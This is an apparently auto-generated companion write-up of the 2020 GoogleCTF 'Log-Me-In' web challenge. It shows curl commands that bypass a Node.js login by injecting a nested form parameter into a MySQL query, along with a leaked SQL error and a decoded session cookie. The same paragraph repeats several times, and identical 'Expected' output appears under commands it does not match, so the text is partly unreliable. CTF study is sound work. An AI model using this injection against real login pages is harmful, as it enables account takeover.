# Log-Me-In

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2A80567D842B41DE`
> Repository: Dvd848/CTFs
> Original path: 2020_GoogleCTF/Log-Me-In.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_GoogleCTF/Log-Me-In.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** 2020 GoogleCTF
**Difficulty:** 

## Description

This is a simple node.js application which offers not much more than a login page. However, we need to login as "Michelle" if we want to get the flag. At first I thought this must be a prototype pollution challenge, targeting: If we could pollute the object prototype and override toLowerCase with logic of our own, we would be able to return "michelle" instead of the actual lower case. But first, we need to find a way to log in with some username in order to pass the qResult.length check. Luckily, admin:admin did the trick: However, I wasn't able to find a way to pollute the prototype and override toLowerCase. Eventually I moved on to try other things, such as sending the same parameter twice

## Concept

This is a simple node.js application which offers not much more than a login page. However, we need to login as "Michelle" if we want to get the flag. At first I thought this must be a prototype pollution challenge, targeting: If we could pollute the object prototype and override toLowerCase with logic of our own, we would be able to return "michelle" instead of the actual lower case. But first, we need to find a way to log in with some username in order to pass the qResult.length check. Luckily, admin:admin did the trick: However, I wasn't able to find a way to pollute the prototype and override toLowerCase. Eventually I moved on to try other things, such as sending the same parameter twice

## Objective

Reproduce the documented solution for Log-Me-In and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, file

## Phases

### exploitation: Solution

This is a simple node.js application which offers not much more than a login page. However, we need to login as "Michelle" if we want to get the flag. At first I thought this must be a prototype pollution challenge, targeting: If we could pollute the object prototype and override toLowerCase with logic of our own, we would be able to return "michelle" instead of the actual lower case. But first, we need to find a way to log in with some username in order to pass the qResult.length check. Luckily

```javascript
if(username.toLowerCase() == targetUser) {
    flag = flagValue
}
```

**Expected:** root@kali:/media/sf_CTFs/google/logmein# curl 'https://log-me-in.web.ctfcompetition.com/login' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw "username=michelle&password[username]=admin" -s -v 2>&1 | grep cookie
< set-cookie: session=eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9; path=/; httponly
< set-cookie: session.sig=bm5eHrmgRjBNmerS49mKNDV_tP4; path=/; httponly
root@kali:/media/sf_CTFs/google/logmein# echo eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9 | base64 -d
{"username":"michelle","flag":"<REDACTED_FLAG>"}

### exploitation: Solution (command 2)

This is a simple node.js application which offers not much more than a login page. However, we need to login as "Michelle" if we want to get the flag. At first I thought this must be a prototype pollution challenge, targeting: If we could pollute the object prototype and override toLowerCase with logic of our own, we would be able to return "michelle" instead of the actual lower case. But first, we need to find a way to log in with some username in order to pass the qResult.length check. Luckily

```bash
root@kali:/media/sf_CTFs/google/logmein# curl 'https://log-me-in.web.ctfcompetition.com/login' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw "username=admin&password=<REDACTED_SECRET>" && echo
Found. Redirecting to /me
```

**Expected:** root@kali:/media/sf_CTFs/google/logmein# curl 'https://log-me-in.web.ctfcompetition.com/login' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw "username=michelle&password[username]=admin" -s -v 2>&1 | grep cookie
< set-cookie: session=eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9; path=/; httponly
< set-cookie: session.sig=bm5eHrmgRjBNmerS49mKNDV_tP4; path=/; httponly
root@kali:/media/sf_CTFs/google/logmein# echo eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9 | base64 -d
{"username":"michelle","flag":"<REDACTED_FLAG>"}

### exploitation: Solution (command 3)

This is a simple node.js application which offers not much more than a login page. However, we need to login as "Michelle" if we want to get the flag. At first I thought this must be a prototype pollution challenge, targeting: If we could pollute the object prototype and override toLowerCase with logic of our own, we would be able to return "michelle" instead of the actual lower case. But first, we need to find a way to log in with some username in order to pass the qResult.length check. Luckily

```bash
root@kali:/media/sf_CTFs/google/logmein# curl 'https://log-me-in.web.ctfcompetition.com/login' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw "username=admin&password=<REDACTED_SECRET>" -s | grep ERROR
                Unknown error: Error: ER_PARSE_ERROR: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near &#39; &#39;michelle&#39; and password = &#39;admin&#39; order by id&#39; at line 1
```

**Expected:** root@kali:/media/sf_CTFs/google/logmein# curl 'https://log-me-in.web.ctfcompetition.com/login' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw "username=michelle&password[username]=admin" -s -v 2>&1 | grep cookie
< set-cookie: session=eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9; path=/; httponly
< set-cookie: session.sig=bm5eHrmgRjBNmerS49mKNDV_tP4; path=/; httponly
root@kali:/media/sf_CTFs/google/logmein# echo eyJ1c2VybmFtZSI6Im1pY2hlbGxlIiwiZmxhZyI6IkNURnthLXByZW1pdW0tZWZmb3J0LWRlc2VydmVzLWEtcHJlbWl1bS1mbGFnfSJ9 | base64 -d
{"username":"michelle","flag":"<REDACTED_FLAG>"}

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_GoogleCTF/Log-Me-In.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_GoogleCTF/Log-Me-In.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
